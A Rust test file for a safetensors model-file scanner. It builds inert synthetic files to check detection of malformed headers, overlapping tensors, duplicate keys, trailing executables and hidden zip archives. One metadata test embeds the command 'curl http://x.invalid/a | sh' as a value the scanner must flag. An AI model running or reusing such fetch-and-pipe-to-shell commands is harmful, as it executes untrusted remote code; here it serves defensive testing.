//! Tests of the safetensors analysis on synthetic, inert files built in
//! memory: headers written as JSON text, zero or marker tensor data,
//! header-only executable stubs, and zip archives of marker members.

use std::sync::Arc;
use std::time::{Duration, Instant};

use super::*;
use crate::budget::{BudgetLimits, StepCaps};
use crate::catalogue::{Catalogue, LevelSourceKind, Severity};
use crate::detect::excluded::{ExcludedCheck, NotInert, check_excluded_regions};
use crate::source::SliceSource;
use crate::testutil::{ZipBuilder, pe_stub};

fn budget() -> Arc<Budget> {
    Budget::new(BudgetLimits::from_engine_limits(
        Instant::now() + Duration::from_secs(60),
        768 * MIB,
        0,
        StepCaps::DEFAULT,
    ))
}

/// `8-byte length | header | data`.
fn file(header: &str, data: &[u8]) -> Vec<u8> {
    let mut v = u64::try_from(header.len()).unwrap().to_le_bytes().to_vec();
    v.extend_from_slice(header.as_bytes());
    v.extend_from_slice(data);
    v
}

fn analyse(bytes: &[u8]) -> Analysis<ModelFacts> {
    let b = budget();
    let src = SliceSource::new(bytes.to_vec(), "model.safetensors");
    analyse_safetensors(&src, &b, Profile::Standard).unwrap()
}

fn ids(a: &Analysis<ModelFacts>) -> Vec<&str> {
    a.findings.iter().map(|f| f.rule().as_str()).collect()
}

fn has(a: &Analysis<ModelFacts>, id: &str) -> bool {
    ids(a).contains(&id)
}

fn st(a: &Analysis<ModelFacts>) -> &SafetensorsFacts {
    match &a.facts.detail {
        FormatFacts::Safetensors(s) => s,
        other => panic!("not safetensors facts: {other:?}"),
    }
}

fn t(name: &str, dtype: &str, shape: &str, s: u64, e: u64) -> String {
    format!("\"{name}\":{{\"dtype\":\"{dtype}\",\"shape\":{shape},\"data_offsets\":[{s},{e}]}}")
}

/// A valid file: `a` F32 [2] (8 bytes) then `b` U8 [4] (4 bytes).
fn valid() -> Vec<u8> {
    let h = format!("{{{},{}}}", t("a", "F32", "[2]", 0, 8), t("b", "U8", "[4]", 8, 12));
    file(&h, &[0u8; 12])
}

fn is_validated(a: &Analysis<ModelFacts>) -> bool {
    matches!(a.facts.coverage, CoverageFacts::Validated { .. })
}

#[test]
fn valid_file_is_clean_and_validated() {
    let a = analyse(&valid());
    assert_eq!(ids(&a), Vec::<&str>::new());
    assert!(a.incomplete.is_none());
    assert!(is_validated(&a));
    assert_eq!(st(&a).tensors.len(), 2);
    assert_eq!(a.facts.summary.parameter_count, Some(6));
    assert_eq!(a.facts.format, ModelFormat::Safetensors);
    // Space padding after the header object is what the format allows.
    let h = format!("{{{}}}      ", t("a", "U8", "[1]", 0, 1));
    assert_eq!(ids(&analyse(&file(&h, &[0]))), Vec::<&str>::new());
}

#[test]
fn reference_coverage_rules() {
    // Gap: `b` starts after a hole.
    let h = format!("{{{},{}}}", t("a", "F32", "[2]", 0, 8), t("b", "U8", "[4]", 12, 16));
    let a = analyse(&file(&h, &[0u8; 16]));
    assert!(has(&a, "PM-ST-004"));
    assert!(!is_validated(&a));
    // Overlap.
    let h = format!("{{{},{}}}", t("a", "F32", "[2]", 0, 8), t("b", "U8", "[4]", 4, 8));
    let a = analyse(&file(&h, &[0u8; 8]));
    assert!(has(&a, "PM-ST-004"));
    assert_eq!(
        a.facts.coverage,
        CoverageFacts::NotValidated {
            reason: CoverageGap::TensorOverlap
        }
    );
    // Out of bounds.
    let h = format!("{{{}}}", t("a", "F32", "[4]", 0, 16));
    let a = analyse(&file(&h, &[0u8; 8]));
    assert!(has(&a, "PM-ST-004"));
    assert_eq!(
        a.facts.coverage,
        CoverageFacts::NotValidated {
            reason: CoverageGap::TensorOutOfBounds
        }
    );
    // Trailing bytes without a magic.
    let mut bytes = valid();
    bytes.extend_from_slice(&[0u8; 6]);
    let a = analyse(&bytes);
    assert_eq!(ids(&a), vec!["PM-ST-006"]);
    // Trailing bytes do not invalidate the tensors' extents.
    assert!(is_validated(&a));
}

#[test]
fn size_and_dtype_rules() {
    // Extent shorter than dtype times shape.
    let h = format!("{{{}}}", t("a", "F32", "[4]", 0, 8));
    assert!(has(&analyse(&file(&h, &[0u8; 8])), "PM-ST-007"));
    // Sub-byte element counts that do not fill bytes.
    let h = format!("{{{}}}", t("a", "F4", "[3]", 0, 2));
    assert!(has(&analyse(&file(&h, &[0u8; 2])), "PM-ST-007"));
    let h = format!("{{{}}}", t("a", "F4", "[4]", 0, 2));
    assert_eq!(ids(&analyse(&file(&h, &[0u8; 2]))), Vec::<&str>::new());
    // The product overflows u64.
    let h = format!("{{{}}}", t("a", "F64", "[4294967296,4294967296]", 0, 0));
    assert!(has(&analyse(&file(&h, &[])), "PM-ST-007"));
    // An unknown dtype is an incomplete run, not a finding.
    let h = format!("{{{}}}", t("a", "Q9", "[2]", 0, 2));
    let a = analyse(&file(&h, &[0u8; 2]));
    assert!(matches!(a.incomplete, Some(Limit::Unsupported(_))));
    assert_eq!(ids(&a), Vec::<&str>::new());
    assert_eq!(
        a.facts.coverage,
        CoverageFacts::NotValidated {
            reason: CoverageGap::UnknownTensorType
        }
    );
}

#[test]
fn duplicate_json_key_flagged() {
    let one = t("a", "U8", "[1]", 0, 1);
    let h = format!("{{{one},{one}}}");
    let a = analyse(&file(&h, &[0]));
    assert!(has(&a, "PM-ST-003"));
    assert_eq!(st(&a).duplicate_keys, vec!["a".to_owned()]);
    // Inside a tensor's info and inside the metadata map.
    let h = r#"{"a":{"dtype":"U8","dtype":"F32","shape":[1],"data_offsets":[0,1]}}"#;
    assert!(has(&analyse(&file(h, &[0])), "PM-ST-003"));
    let h = format!(
        "{{\"__metadata__\":{{\"k\":\"1\",\"k\":\"2\"}},{}}}",
        t("a", "U8", "[1]", 0, 1)
    );
    let a = analyse(&file(&h, &[0]));
    assert_eq!(st(&a).duplicate_keys, vec!["__metadata__/k".to_owned()]);
}

#[test]
fn header_len_overflow_checked() {
    for n in [u64::MAX, u64::MAX - 7, 100_000_001, 9] {
        let mut bytes = n.to_le_bytes().to_vec();
        bytes.extend_from_slice(b"{}");
        let a = analyse(&bytes);
        assert_eq!(ids(&a), vec!["PM-ST-001"], "{n}");
        assert!(!is_validated(&a));
    }
    assert_eq!(ids(&analyse(&[1, 2, 3])), vec!["PM-ST-001"]);
}

#[test]
fn malformed_headers_are_structure_findings() {
    let a = analyse(&file("[1,2]", &[]));
    assert_eq!(ids(&a), vec!["PM-ST-002"]);
    let a = analyse(&file("{\"a\": ", &[]));
    assert_eq!(ids(&a), vec!["PM-ST-002"]);
    // Non-space padding after the object.
    let h = format!("{{{}}}\0\0", t("a", "U8", "[1]", 0, 1));
    assert_eq!(ids(&analyse(&file(&h, &[0]))), vec!["PM-ST-002"]);
    // A tensor entry that is not an object, or lacks fields.
    assert!(has(&analyse(&file("{\"a\":5}", &[])), "PM-ST-002"));
    assert!(has(&analyse(&file("{\"a\":{\"dtype\":\"U8\"}}", &[])), "PM-ST-002"));
    // Not UTF-8.
    let mut bytes = file("{\"a\":\"__\"}", &[]);
    if let Some(p) = bytes.iter().position(|&c| c == b'_')
        && let Some(slot) = bytes.get_mut(p)
    {
        *slot = 0xFF;
    }
    assert!(has(&analyse(&bytes), "PM-ST-002"));
}

#[test]
fn metadata_rules() {
    let tensor = t("a", "U8", "[1]", 0, 1);
    let h = format!(
        "{{\"__metadata__\":{{\"format\":\"pt\",\"n\":5,\"note\":\"a\\u202eb\",\"run\":\"curl http://x.invalid/a | sh\"}},{tensor}}}"
    );
    let a = analyse(&file(&h, &[0]));
    let mut found = ids(&a);
    found.sort_unstable();
    assert_eq!(found, vec!["PM-ST-009", "PM-ST-009", "PM-ST-011"]);
    assert_eq!(st(&a).metadata.len(), 3);
    // A plain URL is benign.
    let h = format!("{{\"__metadata__\":{{\"license\":\"https://example.invalid/license\"}},{tensor}}}");
    assert_eq!(ids(&analyse(&file(&h, &[0]))), Vec::<&str>::new());
    // `__metadata__` that is not a map.
    let h = format!("{{\"__metadata__\":[1],{tensor}}}");
    assert!(has(&analyse(&file(&h, &[0])), "PM-ST-009"));
}

fn with_trailing(trailing: &[u8]) -> Vec<u8> {
    let mut bytes = valid();
    bytes.extend_from_slice(trailing);
    bytes
}

#[test]
fn trailing_pe_is_high() {
    let a = analyse(&with_trailing(&pe_stub()));
    assert_eq!(ids(&a), vec!["PM-ST-005"]);
    let c = Catalogue::compiled().unwrap();
    assert_eq!(c.get("PM-ST-005").unwrap().effective_severity(), Some(Severity::High));
    assert!(c.get("PM-ST-005").unwrap().act_alone);
    let mut elf = b"\x7fELF\x02\x01".to_vec();
    elf.resize(64, 0);
    assert_eq!(ids(&analyse(&with_trailing(&elf))), vec!["PM-ST-005"]);
    // A script head is trailing bytes, not the executable class.
    assert_eq!(ids(&analyse(&with_trailing(b"#!/bin/sh\necho x\n"))), vec!["PM-ST-006"]);
    // MZ without its PE signature is not a PE.
    let mut mz = b"MZ".to_vec();
    mz.resize(0x80, 1);
    assert_eq!(ids(&analyse(&with_trailing(&mz))), vec!["PM-ST-006"]);
}

#[test]
fn trailing_central_directory_is_pm_st_005() {
    let base = u64::try_from(valid().len()).unwrap();
    let zip = ZipBuilder::new().stored("m.txt", b"prx-sd-test-marker");
    // The whole archive after the data area.
    assert_eq!(ids(&analyse(&with_trailing(&zip.build_at(base)))), vec!["PM-ST-005"]);
    // Only the central directory and end record, entries elsewhere (audit MF-M2).
    let central = zip.layout(0, base).central;
    assert_eq!(ids(&analyse(&with_trailing(&central))), vec!["PM-ST-005"]);
    // A bare central header with no consistent end record is trailing bytes only.
    let mut lone = b"PK\x01\x02".to_vec();
    lone.resize(100, 0);
    assert_eq!(ids(&analyse(&with_trailing(&lone))), vec!["PM-ST-006"]);
}

/// A file whose only tensor is `pad` bytes then `zip.locals`, and whose
/// trailing bytes are the archive's central directory.
fn zip_in_data_area(pad: usize, locals_in_view: bool) -> (Vec<u8>, (u64, u64)) {
    let zip = ZipBuilder::new().stored("m.txt", b"prx-sd-test-marker");
    let locals_len = zip.layout(0, 0).locals.len();
    let tensor_len = u64::try_from(pad + locals_len).unwrap();
    let h = format!("{{{}}}", t("a", "U8", &format!("[{tensor_len}]"), 0, tensor_len));
    let data_start = u64::try_from(8 + h.len()).unwrap();
    let end_of_tensor = data_start + tensor_len;
    let (local_base, cd_base) = if locals_in_view {
        (data_start + u64::try_from(pad).unwrap(), end_of_tensor)
    } else {
        (end_of_tensor, end_of_tensor + u64::try_from(locals_len).unwrap())
    };
    let l = zip.layout(local_base, cd_base);
    let mut data = vec![0x11u8; pad];
    if locals_in_view {
        data.extend_from_slice(&l.locals);
    } else {
        data.extend_from_slice(&vec![0x11u8; locals_len]);
    }
    let mut bytes = file(&h, &data);
    if !locals_in_view {
        bytes.extend_from_slice(&l.locals);
    }
    bytes.extend_from_slice(&l.central);
    (bytes, (data_start, tensor_len))
}

#[test]
fn safetensors_view_partial_on_trailing_zip_end_record() {
    let (bytes, extent) = zip_in_data_area(64, true);
    let b = budget();
    let src = SliceSource::new(bytes, "m.safetensors");
    let r = check_excluded_regions(&src, &b, &[extent], None).unwrap();
    assert!(
        matches!(r, ExcludedCheck::NotInert(NotInert::ZipEntryInExcluded { .. })),
        "{r:?}"
    );
}

#[test]
fn safetensors_trailing_zip_outside_data_area_keeps_view_complete() {
    let (bytes, extent) = zip_in_data_area(64, false);
    let b = budget();
    let src = SliceSource::new(bytes.clone(), "m.safetensors");
    assert_eq!(
        check_excluded_regions(&src, &b, &[extent], None).unwrap(),
        ExcludedCheck::Inert
    );
    // The analysis agrees: extents are fine, the archive behind them is PM-ST-005.
    let a = analyse(&bytes);
    assert!(is_validated(&a));
    assert!(has(&a, "PM-ST-005"));
}

#[test]
fn safetensors_view_partial_on_gap() {
    let h = format!("{{{},{}}}", t("a", "F32", "[2]", 0, 8), t("b", "U8", "[4]", 12, 16));
    let a = analyse(&file(&h, &[0u8; 16]));
    assert!(matches!(a.facts.coverage, CoverageFacts::NotValidated { .. }));
}

#[test]
fn view_and_regions_are_recorded() {
    let a = analyse(&with_trailing(&[0u8; 6]));
    let CoverageFacts::Validated {
        view,
        delegated,
        tensor_bytes,
    } = &a.facts.coverage
    else {
        panic!("not validated");
    };
    let header_end = a.facts.regions.first().map(|r| r.len).unwrap();
    assert_eq!(view, &vec![(0, header_end)]);
    assert_eq!(*tensor_bytes, 12);
    assert_eq!(delegated, &vec![(header_end + 12, 6)]);
}

#[test]
fn large_header_is_incomplete_when_the_budget_refuses_it() {
    let h = format!("{{{}}}", t("a", "U8", "[1]", 0, 1));
    let bytes = file(&h, &[0]);
    let b = Budget::new(BudgetLimits::from_engine_limits(
        Instant::now() + Duration::from_secs(60),
        16,
        0,
        StepCaps::DEFAULT,
    ));
    let src = SliceSource::new(bytes, "m.safetensors");
    let a = analyse_safetensors(&src, &b, Profile::Quick).unwrap();
    assert!(matches!(a.incomplete, Some(Limit::Memory { .. })));
}

// ---- shard index ----

fn index(json: &str, ctx: &ShardContext) -> Analysis<ModelFacts> {
    let b = budget();
    let src = SliceSource::new(json.as_bytes().to_vec(), "model.safetensors.index.json");
    analyse_safetensors_index(&src, ctx, &b).unwrap()
}

fn shard(file: &str, tensors: &[&str]) -> ShardTensors {
    ShardTensors {
        file: file.to_owned(),
        tensors: tensors.iter().map(|s| (*s).to_owned()).collect(),
    }
}

const INDEX: &str = r#"{"metadata":{"total_size":8},"weight_map":{"a":"s1.safetensors","b":"s2.safetensors"}}
"#;

#[test]
fn consistent_shard_index_is_clean() {
    let ctx = ShardContext {
        entries: Some(vec!["s1.safetensors".into(), "s2.safetensors".into()]),
        shards: Some(vec![shard("s1.safetensors", &["a"]), shard("s2.safetensors", &["b"])]),
    };
    let a = index(INDEX, &ctx);
    assert_eq!(ids(&a), Vec::<&str>::new());
    assert_eq!(a.facts.format, ModelFormat::SafetensorsIndex);
    assert_eq!(a.facts.summary.tensor_count, Some(2));
    // Without context nothing is reported and nothing is claimed.
    assert_eq!(ids(&index(INDEX, &ShardContext::default())), Vec::<&str>::new());
}

#[test]
fn shard_index_mismatch() {
    // A shard the folder lacks.
    let ctx = ShardContext {
        entries: Some(vec!["s1.safetensors".into()]),
        shards: None,
    };
    assert_eq!(ids(&index(INDEX, &ctx)), vec!["PM-ST-010"]);
    // A tensor the shard does not hold, and a tensor held by two shards.
    let ctx = ShardContext {
        entries: None,
        shards: Some(vec![
            shard("s1.safetensors", &["a", "b"]),
            shard("s2.safetensors", &["b"]),
        ]),
    };
    assert_eq!(ids(&index(INDEX, &ctx)), vec!["PM-ST-010"]);
    let ctx = ShardContext {
        entries: None,
        shards: Some(vec![shard("s1.safetensors", &[]), shard("s2.safetensors", &["b"])]),
    };
    assert_eq!(ids(&index(INDEX, &ctx)), vec!["PM-ST-010"]);
    // A tensor listed in two shards by a duplicate key, and a shard name that leaves the folder.
    let dup = r#"{"weight_map":{"a":"s1.safetensors","a":"s2.safetensors"}}"#;
    assert!(has(&index(dup, &ShardContext::default()), "PM-ST-010"));
    let escape = r#"{"weight_map":{"a":"../other/s1.safetensors"}}"#;
    assert!(has(&index(escape, &ShardContext::default()), "PM-ST-010"));
}

#[test]
fn shard_index_that_is_not_an_index_is_incomplete() {
    for text in ["[]", "{\"metadata\":{}}", "{\"weight_map\":", "{\"weight_map\":5}"] {
        let a = index(text, &ShardContext::default());
        assert!(matches!(a.incomplete, Some(Limit::Unsupported(_))), "{text}");
    }
}

// ---- catalogue ----

#[test]
fn every_rule_id_is_in_the_catalogue() {
    let c = Catalogue::compiled().unwrap();
    let sources = [
        include_str!("mod.rs"),
        include_str!("layout.rs"),
        include_str!("index.rs"),
        include_str!("header.rs"),
    ];
    let mut seen = std::collections::BTreeSet::new();
    for src in sources {
        for (at, _) in src.match_indices("\"PM-") {
            let id: String = src
                .get(at + 1..)
                .unwrap_or_default()
                .chars()
                .take_while(|c| c.is_ascii_alphanumeric() || *c == '-')
                .collect();
            let rule = c.get(&id).unwrap_or_else(|| panic!("{id} missing from the catalogue"));
            assert_eq!(rule.engine, "model-safetensors", "{id}");
            assert_ne!(
                rule.level_source,
                LevelSourceKind::Limit,
                "{id} is a limit, not a finding"
            );
            seen.insert(id);
        }
    }
    // Every finding rule of the engine is reachable; PM-ST-008 is the incomplete run.
    let expected: std::collections::BTreeSet<String> =
        (1..=11).filter(|n| *n != 8).map(|n| format!("PM-ST-{n:03}")).collect();
    assert_eq!(seen, expected);
    assert_eq!(c.get("PM-ST-008").unwrap().level_source, LevelSourceKind::Limit);
}
